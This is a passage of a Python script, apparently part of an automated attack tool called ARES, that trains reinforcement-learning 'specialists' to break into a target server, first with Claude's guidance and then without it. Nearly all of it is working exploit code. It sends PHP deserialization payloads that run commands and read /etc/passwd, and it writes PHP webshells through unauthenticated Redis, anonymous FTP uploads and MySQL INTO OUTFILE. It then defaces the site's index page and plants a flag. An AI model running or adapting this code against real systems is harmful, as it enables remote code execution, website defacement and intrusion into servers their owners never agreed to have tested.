            body_sample = live[ep].get('body_sample', '') if isinstance(live[ep], dict) else str(live[ep])
            if 'serial' in body_sample.lower() or 'debug' in body_sample.lower() or 'data' in body_sample.lower():
                s(f'  Potential deser target: {ep}', '93')

                # Try deserialization payloads
                deser_payloads = []
                # PHP AdminAction class (common CTF pattern)
                for cmd in ['id', 'whoami', 'cat /etc/passwd']:
                    obj = f'O:11:"AdminAction":1:{{s:3:"cmd";s:{len(cmd)}:"{cmd}";}}'
                    deser_payloads.append((obj, 'php_unserialize'))
                    deser_payloads.append((base64.b64encode(obj.encode()).decode(), 'php_unserialize_b64'))
                # Generic stdClass
                deser_payloads.append(('O:8:"stdClass":0:{}', 'probe_deserializer'))

                for param in ['data', 'payload', 'object', 'input', 'serialized', 'obj']:
                    for action_val in ['debug', 'deserialize', 'process', 'load', 'exec', '']:
                        for payload, technique in deser_payloads:
                            try:
                                enc = urllib.parse.quote(payload)
                                action_str = f'action={action_val}&' if action_val else ''
                                url = f'{ep}?{action_str}{param}={enc}'
                                st, body, _ = await _http_request(target, port, url, timeout=5)
                                rce = 'uid=' in body and 'gid=' in body

                                d_ctx = AttackContext(target=target, port=port)
                                d_state = deser_spec.get_specialist_state_key(d_ctx)
                                reward = 10.0 if rce else -0.5
                                deser_spec.update_q_value(d_state, technique, reward, d_state)

                                if rce:
                                    deser_spec.success_history.append(True)
                                    s(f'RCE via deserialization! {ep}?{action_str}{param}=', '91')
                                    elapsed = time.time() - start

                                    def _mk_deser(t, p, e, pa, act):
                                        async def fn(cmd):
                                            obj = f'O:11:"AdminAction":1:{{s:3:"cmd";s:{len(cmd)}:"{cmd}";}}'
                                            b64 = base64.b64encode(obj.encode()).decode()
                                            enc = urllib.parse.quote(b64)
                                            a = f'action={act}&' if act else ''
                                            await _http_request(t, p, f'{e}?{a}{pa}={enc}', timeout=5)
                                        return fn

                                    deser_spec.specialty_knowledge['working_deser'] = {
                                        'endpoint': ep, 'param': param, 'action': action_val,
                                        'class': 'AdminAction',
                                    }
                                    return {
                                        'time': elapsed, 'specialist': 'deser',
                                        'technique': technique,
                                        'param': param, 'endpoint': ep, 'steps': step[0],
                                        'chain': f'deser:{technique} on {ep}?action={action_val}&{param}=',
                                        'auth_bypass': '',
                                        'exec_fn': _mk_deser(target, port, ep, param, action_val),
                                        'ai_plan': ai_plan,
                                    }
                            except:
                                pass

    # ── PHASE 10: SERVICE EXPLOITS (Redis, FTP, MySQL) ──
    s('Checking service exploits (Redis, FTP, MySQL)...', '96')
    import socket

    # Redis exploit
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(3)
        sock.connect((target, 6379))
        sock.send(b'PING\r\n')
        resp = sock.recv(1024)
        if b'PONG' in resp:
            s('  Redis OPEN — writing webshell...', '93')
            cmds = [
                b'CONFIG SET dir /var/www/html/\r\n',
                b'CONFIG SET dbfilename ares_shell.php\r\n',
                b'SET shell "<?php system($_GET[\'c\']); ?>"\r\n',
                b'SAVE\r\n',
            ]
            for cmd in cmds:
                sock.send(cmd)
                sock.recv(1024)
            sock.close()

            # Wait for file write and test
            import asyncio
            await asyncio.sleep(1)
            st, body, _ = await _http_request(target, port, '/ares_shell.php?c=id', timeout=5)
            if 'uid=' in body:
                s('RCE via Redis webshell!', '91')
                elapsed = time.time() - start
                brute_spec = meta.specialists['brute']
                brute_spec.success_history.append(True)
                brute_spec.specialty_knowledge['redis_exploit'] = True
                return {
                    'time': elapsed, 'specialist': 'brute',
                    'technique': 'redis_webshell',
                    'param': 'c', 'endpoint': '/ares_shell.php', 'steps': step[0],
                    'chain': 'redis:unauth -> CONFIG SET dir -> webshell -> cmdi',
                    'auth_bypass': 'redis:6379 no auth',
                    'exec_fn': make_exec(target, port, '/ares_shell.php', 'c'),
                    'ai_plan': ai_plan,
                }
        sock.close()
    except:
        pass

    # FTP exploit
    try:
        import ftplib
        ftp = ftplib.FTP()
        ftp.connect(target, 21, timeout=5)
        ftp.login('anonymous', '')
        s('  FTP anonymous login OK — uploading webshell...', '93')
        import io
        shell_content = io.BytesIO(b"<?php system($_GET['c']); ?>")
        ftp.storbinary('STOR ares_ftp_shell.php', shell_content)
        ftp.quit()

        import asyncio
        await asyncio.sleep(1)
        st, body, _ = await _http_request(target, port, '/ares_ftp_shell.php?c=id', timeout=5)
        if 'uid=' in body:
            s('RCE via FTP webshell upload!', '91')
            elapsed = time.time() - start
            brute_spec = meta.specialists['brute']
            brute_spec.success_history.append(True)
            brute_spec.specialty_knowledge['ftp_exploit'] = True
            return {
                'time': elapsed, 'specialist': 'brute',
                'technique': 'ftp_webshell',
                'param': 'c', 'endpoint': '/ares_ftp_shell.php', 'steps': step[0],
                'chain': 'ftp:anonymous -> upload webshell -> cmdi',
                'auth_bypass': 'ftp:anonymous',
                'exec_fn': make_exec(target, port, '/ares_ftp_shell.php', 'c'),
                'ai_plan': ai_plan,
            }
    except:
        pass

    # MySQL exploit
    try:
        import subprocess
        result = subprocess.run(
            ['mysql', '-h', target, '-u', 'root', '--skip-password', '-e',
             "SELECT 'test_ares_mysql_connection';"],
            capture_output=True, text=True, timeout=10)
        if 'test_ares_mysql_connection' in result.stdout:
            s('  MySQL root no-password OK — writing webshell...', '93')
            subprocess.run(
                ['mysql', '-h', target, '-u', 'root', '--skip-password', '-e',
                 "SELECT '<?php system($_GET[\"c\"]); ?>' INTO OUTFILE '/var/www/html/ares_mysql_shell.php';"],
                capture_output=True, text=True, timeout=10)

            import asyncio
            await asyncio.sleep(1)
            st, body, _ = await _http_request(target, port, '/ares_mysql_shell.php?c=id', timeout=5)
            if 'uid=' in body:
                s('RCE via MySQL INTO OUTFILE!', '91')
                elapsed = time.time() - start
                sqli_spec = meta.specialists['sqli']
                sqli_spec.success_history.append(True)
                sqli_spec.specialty_knowledge['mysql_outfile'] = True
                return {
                    'time': elapsed, 'specialist': 'sqli',
                    'technique': 'mysql_outfile',
                    'param': 'c', 'endpoint': '/ares_mysql_shell.php', 'steps': step[0],
                    'chain': 'mysql:root_nopass -> INTO OUTFILE webshell -> cmdi',
                    'auth_bypass': 'mysql:root no password',
                    'exec_fn': make_exec(target, port, '/ares_mysql_shell.php', 'c'),
                    'ai_plan': ai_plan,
                }
    except:
        pass

    s(f'No RCE after {step[0]} steps', '91')
    return None


async def plant_flag(exec_fn, target, cycle, specialist, technique, mode):
    await exec_fn(f'echo "CURRAHEE - 3 MILES UP 3 MILES DOWN" > /var/www/html/flag.txt')
    await exec_fn(f'echo "Cycle {cycle} | {specialist} | {technique}" >> /var/www/html/flag.txt')
    await exec_fn(f'echo "Mode: {mode}" >> /var/www/html/flag.txt')
    await exec_fn('date >> /var/www/html/flag.txt')
    html = (
        '<html><head><title>CAPTURED</title></head>'
        '<body style="background:#0a0e17;color:#2dff6e;font-family:monospace;text-align:center;padding:60px">'
        f'<h1 style="font-size:48px;text-shadow:0 0 20px #2dff6e">CAPTURED</h1>'
        f'<h2 style="color:#3e9fff">ARES v3.0 — {mode}</h2>'
        f'<div style="background:#131d33;padding:20px;border-radius:10px;display:inline-block;margin:20px;border:1px solid #1e2d4a">'
        f'<p>Cycle: {cycle} | Specialist: {specialist}</p>'
        f'<p>Technique: {technique}</p></div>'
        '<h3 style="color:#ff3e3e;margin-top:30px">CURRAHEE</h3></body></html>'
    )
    await exec_fn(f"cat > /var/www/html/index.html << 'HTMLEOF'\n{html}\nHTMLEOF")
    s, b, _ = await _http_request(target, 80, '/flag.txt', timeout=5)
    return 'CURRAHEE' in b


async def reset_via_rce(exec_fn):
    await exec_fn('echo "NO FLAG YET" > /var/www/html/flag.txt')
    html = ('<html><body style="background:#0a0e17;color:#3e9fff;font-family:monospace;'
            'text-align:center;padding:60px"><h1>ARES TARGET RANGE</h1>'
            '<p style="color:#2dff6e">ACTIVE</p></body></html>')
    await exec_fn(f"echo '{html}' > /var/www/html/index.html")


async def main():
    global TARGET
    if len(sys.argv) < 2:
        print('Usage: python3 scripts/train_specialists.py <target> [train_cycles] [test_cycles]')
        sys.exit(1)

    TARGET = sys.argv[1]
    train_cycles = int(sys.argv[2]) if len(sys.argv) > 2 else 5
    test_cycles = int(sys.argv[3]) if len(sys.argv) > 3 else 5

    meta = MetaCoordinator()
    distiller = Distiller()
    load_models(meta)

    pr(f'\n{"="*70}', '91')
    pr(f'  ARES SPECIALIST TRAINING + DISTILLATION', '91')
    pr(f'  Target: {TARGET}', '91')
    pr(f'  Phase 1: {train_cycles} cycles WITH Claude AI (teaching)', '95')
    pr(f'  Phase 2: Distill decisions into Q-tables', '93')
    pr(f'  Phase 3: {test_cycles} cycles WITHOUT Claude (testing)', '92')
    pr(f'  AI: {"ONLINE" if ai_available() else "OFFLINE"}', '95')
    pr(f'{"="*70}', '91')

    # ═══════════════════════════════════════════════════════
    #  PHASE 1: CLAUDE TEACHES
    # ═══════════════════════════════════════════════════════
    pr(f'\n  ▶ PHASE 1: CLAUDE AI TRAINING ({train_cycles} cycles)', '95')
    pr(f'  {"─"*60}', '90')
    train_results = []
    last_exec_fn = None

    for cycle in range(1, train_cycles + 1):
        pr(f'\n  ┌─ Train Cycle {cycle}/{train_cycles} ─────────────────────────', '96')

        result = await run_attack(TARGET, PORT, meta, distiller, use_ai=True, cycle_num=cycle)

        if result:
            train_results.append(result)
            pr(f'  │ ✓ CAPTURED in {result["time"]:.1f}s ({result["steps"]} steps)', '92')
            pr(f'  │ ✓ {result["chain"]}', '92')

            # Record decision for distillation
            decision = Decision(
                timestamp=time.time(), target=TARGET,
                endpoints=list((await scan_endpoints(TARGET, PORT)).keys()),
                recon_summary=result.get('ai_plan', {}).get('reasoning', ''),
                priority_endpoints=result.get('ai_plan', {}).get('priority_endpoints', []),
                recommended_params=result.get('ai_plan', {}).get('params_to_try', {}),
                attack_order=result.get('ai_plan', {}).get('attack_order', []),
                auth_hints=result.get('ai_plan', {}).get('auth_hints', []),
                reasoning=result.get('ai_plan', {}).get('reasoning', ''),
                auth_bypass_found=result.get('auth_bypass', ''),
                rce_achieved=True, rce_chain=result['chain'],
                rce_time=result['time'],
                specialist_used=result['specialist'],
                technique_used=result['technique'],
                param_used=result.get('param', ''),
                endpoint_used=result.get('endpoint', ''),
                total_steps=result['steps'],
            )
            distiller.record_decision(decision)

            # Plant flag
            flagged = await plant_flag(result['exec_fn'], TARGET, cycle,
                                       result['specialist'], result['technique'], 'CLAUDE AI')
            if flagged:
                pr(f'  │ ✓ FLAG PLANTED', '92')
            last_exec_fn = result['exec_fn']

            # Reset for next cycle
            if cycle < train_cycles:
                await asyncio.sleep(3)
                await reset_via_rce(result['exec_fn'])
        else:
            pr(f'  │ ✗ FAILED', '91')
            # Record failure
            decision = Decision(
                timestamp=time.time(), target=TARGET,
                endpoints=[], recon_summary='', priority_endpoints=[],
                recommended_params={}, attack_order=[], auth_hints=[],
                reasoning='', auth_bypass_found='', rce_achieved=False,
                rce_chain='', rce_time=0, specialist_used='', technique_used='',
                param_used='', endpoint_used='', total_steps=0,
            )
            distiller.record_decision(decision)

        pr(f'  └{"─"*55}', '96')
        save_models(meta)

    # ═══════════════════════════════════════════════════════
    #  PHASE 2: DISTILL INTO Q-TABLES
    # ═══════════════════════════════════════════════════════
    pr(f'\n  ▶ PHASE 2: DISTILLING {len(distiller.decisions)} DECISIONS INTO Q-TABLES', '93')
    updates = distiller.distill_to_specialists(meta)
    for sid, count in updates.items():
        if count > 0:
            pr(f'    {sid}: {count} Q-table updates', '93')
    save_models(meta)

    stats = distiller.get_stats()
    pr(f'    Playbook: {stats["playbook_entries"]}', '93')

    # Show what the playbook learned
    playbook_rec = distiller.get_offline_recommendation(ENDPOINTS)
    if playbook_rec.get('priority_endpoint'):
        pr(f'    Learned: target={playbook_rec["priority_endpoint"]}, '
           f'specialist={playbook_rec["specialist"]}, '
           f'params={playbook_rec["params"]}', '93')

    # ═══════════════════════════════════════════════════════
    #  PHASE 3: TEST WITHOUT CLAUDE
    # ═══════════════════════════════════════════════════════
    pr(f'\n  ▶ PHASE 3: TESTING WITHOUT CLAUDE ({test_cycles} cycles)', '92')
    pr(f'  {"─"*60}', '90')

    # Reset target
    if last_exec_fn:
        await reset_via_rce(last_exec_fn)
        await asyncio.sleep(2)

    test_results = []
    for cycle in range(1, test_cycles + 1):
        pr(f'\n  ┌─ Test Cycle {cycle}/{test_cycles} (NO API) ──────────────────', '96')

        result = await run_attack(TARGET, PORT, meta, distiller, use_ai=False, cycle_num=cycle)

        if result:
            test_results.append(result)
            pr(f'  │ ✓ CAPTURED in {result["time"]:.1f}s ({result["steps"]} steps)', '92')
            pr(f'  │ ✓ {result["chain"]}', '92')

            flagged = await plant_flag(result['exec_fn'], TARGET, cycle,
                                       result['specialist'], result['technique'], 'INDEPENDENT (no API)')
            if flagged:
                pr(f'  │ ✓ FLAG PLANTED — http://{TARGET}/', '92')

            if cycle < test_cycles:
                await asyncio.sleep(3)
                await reset_via_rce(result['exec_fn'])
        else:
            pr(f'  │ ✗ FAILED (specialist needs more training)', '91')

        pr(f'  └{"─"*55}', '96')

    # ═══════════════════════════════════════════════════════
    #  FINAL REPORT
    # ═══════════════════════════════════════════════════════
    train_wins = [r for r in train_results if r.get('chain')]
    train_times = [r['time'] for r in train_wins]
    test_wins = [r for r in test_results if r.get('chain')]
    test_times = [r['time'] for r in test_wins]

    pr(f'\n{"="*70}', '91')
    pr(f'  TRAINING + DISTILLATION RESULTS', '97')
    pr(f'{"="*70}', '91')
    pr(f'  WITH Claude AI:    {len(train_wins)}/{train_cycles} captures '
       f'({len(train_wins)/max(1,train_cycles)*100:.0f}%)'
       f'{f" | avg {sum(train_times)/len(train_times):.1f}s" if train_times else ""}', '95')
    pr(f'  WITHOUT Claude AI: {len(test_wins)}/{test_cycles} captures '
       f'({len(test_wins)/max(1,test_cycles)*100:.0f}%)'
       f'{f" | avg {sum(test_times)/len(test_times):.1f}s" if test_times else ""}', '92')

    if train_times and test_times:
        improvement = (1 - sum(test_times)/len(test_times) / (sum(train_times)/len(train_times))) * 100
        pr(f'  Speed change: {improvement:+.0f}% (negative = faster without AI)', '97')

    pr(f'\n  Q-table sizes:', '90')
    conv = meta.get_all_convergence()
    for key, data in conv.items():
        q = data.get('q_table_size', 0)
        if q > 0:
            extra = f', success={data["recent_success_rate"]:.0%}' if 'recent_success_rate' in data else ''
            pr(f'    {key:6s}: {q} entries{extra}', '90')

    pr(f'\n  Distillation stats:', '90')
    for k, v in distiller.get_stats().items():
        pr(f'    {k}: {v}', '90')

    pr(f'{"="*70}', '91')


if __name__ == '__main__':
    asyncio.run(main())
